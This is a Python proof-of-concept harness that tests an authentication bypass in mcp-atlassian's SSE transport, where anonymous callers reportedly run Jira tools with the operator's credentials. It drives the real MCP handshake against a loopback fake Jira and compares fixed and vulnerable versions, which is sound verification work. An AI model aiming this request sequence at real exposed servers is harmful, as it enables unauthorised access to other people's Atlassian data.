#!/usr/bin/env python3
"""Exercise one installed mcp-atlassian release over its real SSE transport.

vulnz-6955 / CVE-2026-152979: in 0.22.0 ``UserTokenMiddleware`` only matches
the streamable-HTTP path (``/mcp``).  For ``--transport sse`` the real paths are
``GET /sse`` and ``POST /messages/?session_id=...``; neither matches, so the
middleware neither parses the caller's ``Authorization`` header nor enforces the
transport-boundary 401.  With the documented ``ALLOW_GLOBAL_CRED_FALLBACK=true``
SSE setup an anonymous caller therefore executes tools with the operator's
Atlassian credentials.

This harness starts the real CLI (``--transport sse``) from the selected venv,
points ``JIRA_URL`` at a loopback fake Jira, and drives the real MCP SSE
handshake (initialize, notifications/initialized, tools/call jira_search) with a
plain HTTP client.  Four scenarios isolate the middleware behaviour:

  default_unauth       no header, global fallback off (secure default)
  default_basic_user   caller Basic credential, global fallback off
  fallback_unauth      no header, global fallback on (documented SSE setup)
  fallback_basic_user  caller Basic credential, global fallback on

Nothing here touches the network beyond 127.0.0.1 listeners.  One
``RESULT_JSON:`` line is printed for the driver.
"""

import argparse
import base64
import http.client
import json
import os
import socket
import subprocess
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlsplit

OPERATOR_USER = "operator@target.example"
OPERATOR_TOKEN = "OPERATOR-SECRET-TOKEN"
USER_USER = "user@target.example"
USER_TOKEN = "USER-SECRET-TOKEN"

EXPECTED_AUTH = {
    "operator": "Basic "
    + base64.b64encode(f"{OPERATOR_USER}:{OPERATOR_TOKEN}".encode()).decode(),
    "user": "Basic "
    + base64.b64encode(f"{USER_USER}:{USER_TOKEN}".encode()).decode(),
}

SCENARIOS = {
    "default_unauth": {"fallback": False, "credential": "none"},
    "default_basic_user": {"fallback": False, "credential": "basic"},
    "fallback_unauth": {"fallback": True, "credential": "none"},
    "fallback_basic_user": {"fallback": True, "credential": "basic"},
}


class Upstream:
    """Loopback fake Jira that records method, endpoint and caller identity."""

    def __init__(self):
        self.requests = []
        outer = self

        class Handler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, *args):
                pass

            def _body(self):
                if self.path.startswith("/rest/api/2/search"):
                    return json.dumps(
                        {"issues": [], "total": 0, "startAt": 0, "maxResults": 50}
                    ).encode()
                if self.path.startswith("/rest/api/2/myself"):
                    return json.dumps(
                        {
                            "accountId": "user-account-id",
                            "emailAddress": USER_USER,
                            "displayName": "PoC User",
                        }
                    ).encode()
                return b"{}"

            def _record(self, method):
                raw_auth = self.headers.get("Authorization")
                identity = "none"
                for name, value in EXPECTED_AUTH.items():
                    if raw_auth == value:
                        identity = name
                        break
                if identity == "none" and raw_auth:
                    identity = "other"
                outer.requests.append(
                    {
                        "method": method,
                        "endpoint": urlsplit(self.path).path,
                        "identity": identity,
                    }
                )

            def do_GET(self):  # noqa: N802 - BaseHTTPRequestHandler API
                self._record("GET")
                body = self._body()
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def do_POST(self):  # noqa: N802 - BaseHTTPRequestHandler API
                length = int(self.headers.get("Content-Length") or 0)
                self.rfile.read(length)
                self._record("POST")
                body = self._body()
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()

    @property
    def port(self):
        return self.server.server_address[1]

    def close(self):
        self.server.shutdown()
        self.server.server_close()


class SSEClient:
    """Minimal SSE reader: records the HTTP status and parsed events."""

    def __init__(self, port, path, auth):
        self.sock = socket.create_connection(("127.0.0.1", port), timeout=15)
        request = (
            f"GET {path} HTTP/1.1\r\n"
            f"Host: 127.0.0.1:{port}\r\n"
            "Accept: text/event-stream\r\n"
        )
        if auth:
            request += f"Authorization: {auth}\r\n"
        request += "\r\n"
        self.sock.sendall(request.encode())

        buf = b""
        while b"\r\n\r\n" not in buf:
            chunk = self.sock.recv(4096)
            if not chunk:
                break
            buf += chunk
        head, rest = buf.split(b"\r\n\r\n", 1)
        self.status = int(head.split(b" ", 2)[1])
        self.rest = rest
        self.events = []
        self.lock = threading.Lock()
        self.stop = False
        self.thread = None
        if self.status == 200:
            self.thread = threading.Thread(target=self._reader, daemon=True)
            self.thread.start()

    def _reader(self):
        self.sock.settimeout(0.5)
        pending = self.rest.decode("utf-8", "replace")
        while not self.stop:
            try:
                chunk = self.sock.recv(4096)
            except socket.timeout:
                continue
            except OSError:
                break
            if not chunk:
                break
            pending += chunk.decode("utf-8", "replace")
            pending = self._parse(pending)

    def _parse(self, text):
        text = text.replace("\r\n", "\n")
        while "\n\n" in text:
            block, text = text.split("\n\n", 1)
            event = {"event": "message", "data": ""}
            for line in block.splitlines():
                if line.startswith("event:"):
                    event["event"] = line[6:].strip()
                elif line.startswith("data:"):
                    value = line[5:].strip()
                    event["data"] += ("\n" if event["data"] else "") + value
            with self.lock:
                self.events.append(event)
        return text

    def snapshot(self):
        with self.lock:
            return list(self.events)

    def close(self):
        self.stop = True
        try:
            self.sock.close()
        except OSError:
            pass


def free_port():
    sock = socket.socket()
    sock.bind(("127.0.0.1", 0))
    port = sock.getsockname()[1]
    sock.close()
    return port


def wait_port(port, timeout=25):
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            probe = socket.create_connection(("127.0.0.1", port), timeout=0.3)
            probe.close()
            return True
        except OSError:
            time.sleep(0.1)
    return False


def post_json(port, path, auth, payload):
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=30)
    headers = {"Content-Type": "application/json"}
    if auth:
        headers["Authorization"] = auth
    conn.request("POST", path, body=json.dumps(payload), headers=headers)
    response = conn.getresponse()
    body = response.read()
    conn.close()
    return response.status, body.decode("utf-8", "replace")


def summarize_tool_event(event):
    if not event:
        return {"present": False, "is_error": None, "kind": None}
    try:
        data = json.loads(event["data"])
        result = data.get("result") or {}
        content = result.get("content") or []
        text = ""
        if content and isinstance(content[0], dict):
            text = str(content[0].get("text") or "")
        is_error = result.get("isError")
        if "refusing to serve an unauthenticated request" in text:
            kind = "global_fallback_refused"
        elif is_error:
            kind = "tool_error"
        else:
            kind = "ok"
        return {"present": True, "is_error": is_error, "kind": kind}
    except (ValueError, TypeError, KeyError):
        return {"present": True, "is_error": None, "kind": "unparseable"}


def run_scenario(version, scenario, config, venv):
    upstream = Upstream()
    port = free_port()
    log = tempfile.NamedTemporaryFile(prefix=f"vulnz-6955-{version}-{scenario}-", delete=False)
    env = dict(os.environ)
    env.update(
        {
            "JIRA_URL": f"http://127.0.0.1:{upstream.port}",
            "JIRA_USERNAME": OPERATOR_USER,
            "JIRA_API_TOKEN": OPERATOR_TOKEN,
            "TRANSPORT": "sse",
            "HOST": "127.0.0.1",
            "PORT": str(port),
            "PYTHONUNBUFFERED": "1",
            "PYTHONDONTWRITEBYTECODE": "1",
        }
    )
    if config["fallback"]:
        env["ALLOW_GLOBAL_CRED_FALLBACK"] = "true"
    else:
        env.pop("ALLOW_GLOBAL_CRED_FALLBACK", None)

    auth = EXPECTED_AUTH["user"] if config["credential"] == "basic" else None
    server = subprocess.Popen(
        [os.path.join(venv, "bin", "mcp-atlassian")],
        env=env,
        stdout=log,
        stderr=subprocess.STDOUT,
        start_new_session=True,
    )

    observation = {
        "version": version,
        "scenario": scenario,
        "fallback": config["fallback"],
        "credential": config["credential"],
        "get_sse_status": None,
        "post_statuses": [],
        "session_established": False,
        "tool": {"present": False, "is_error": None, "kind": None},
        "upstream": [],
    }
    sse = None
    try:
        if not wait_port(port):
            observation["error"] = "server did not listen"
            return observation

        sse = SSEClient(port, "/sse", auth)
        observation["get_sse_status"] = sse.status

        session_id = None
        if sse.status == 200:
            deadline = time.time() + 15
            while time.time() < deadline and not session_id:
                for event in sse.snapshot():
                    if event["event"] == "endpoint" and "session_id=" in event["data"]:
                        session_id = (
                            event["data"].split("session_id=", 1)[1].split("&", 1)[0].strip()
                        )
                        break
                if not session_id:
                    time.sleep(0.1)

        if session_id:
            observation["session_established"] = True
            message_path = f"/messages/?session_id={session_id}"
            requests = [
                {
                    "jsonrpc": "2.0",
                    "id": 0,
                    "method": "initialize",
                    "params": {
                        "protocolVersion": "2024-11-05",
                        "capabilities": {},
                        "clientInfo": {"name": "vulnz-6955-poc", "version": "1"},
                    },
                },
                {"jsonrpc": "2.0", "method": "notifications/initialized"},
                {
                    "jsonrpc": "2.0",
                    "id": 1,
                    "method": "tools/call",
                    "params": {
                        "name": "jira_search",
                        "arguments": {"jql": "attacker=payload", "limit": 1},
                    },
                },
            ]
            for payload in requests:
                status, _ = post_json(port, message_path, auth, payload)
                observation["post_statuses"].append(status)
                time.sleep(0.3)

            deadline = time.time() + 25
            tool_event = None
            while time.time() < deadline and not tool_event:
                for event in sse.snapshot():
                    if event["event"] != "message":
                        continue
                    if '"id":1' in event["data"] or '"id": 1' in event["data"]:
                        tool_event = event
                        break
                if not tool_event:
                    time.sleep(0.2)
            observation["tool"] = summarize_tool_event(tool_event)
        else:
            # No SSE session (fixed default_unauth).  Probe the message
            # endpoint directly; the transport boundary must still reject it.
            status, _ = post_json(
                port,
                "/messages/?session_id=missing",
                auth,
                {
                    "jsonrpc": "2.0",
                    "id": 1,
                    "method": "tools/call",
                    "params": {
                        "name": "jira_search",
                        "arguments": {"jql": "attacker=payload", "limit": 1},
                    },
                },
            )
            observation["post_statuses"].append(status)

        observation["upstream"] = list(upstream.requests)
        return observation
    finally:
        if sse is not None:
            sse.close()
        try:
            os.killpg(os.getpgid(server.pid), 15)
        except OSError:
            pass
        try:
            server.wait(5)
        except subprocess.TimeoutExpired:
            try:
                os.killpg(os.getpgid(server.pid), 9)
            except OSError:
                pass
            server.wait(5)
        upstream.close()
        log.close()
        try:
            os.unlink(log.name)
        except OSError:
            pass


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--version", required=True)
    parser.add_argument("--venv", required=True)
    parser.add_argument("--scenario", required=True, choices=sorted(SCENARIOS))
    args = parser.parse_args()
    try:
        observation = run_scenario(
            args.version, args.scenario, SCENARIOS[args.scenario], args.venv
        )
        observation["ok"] = "error" not in observation
    except Exception as exc:  # noqa: BLE001 - surface harness failure as data
        observation = {
            "version": args.version,
            "scenario": args.scenario,
            "ok": False,
            "error": f"{type(exc).__name__}: {exc}",
        }
    print("RESULT_JSON:" + json.dumps(observation, sort_keys=True))
    sys.exit(0 if observation.get("ok") else 1)


if __name__ == "__main__":
    main()
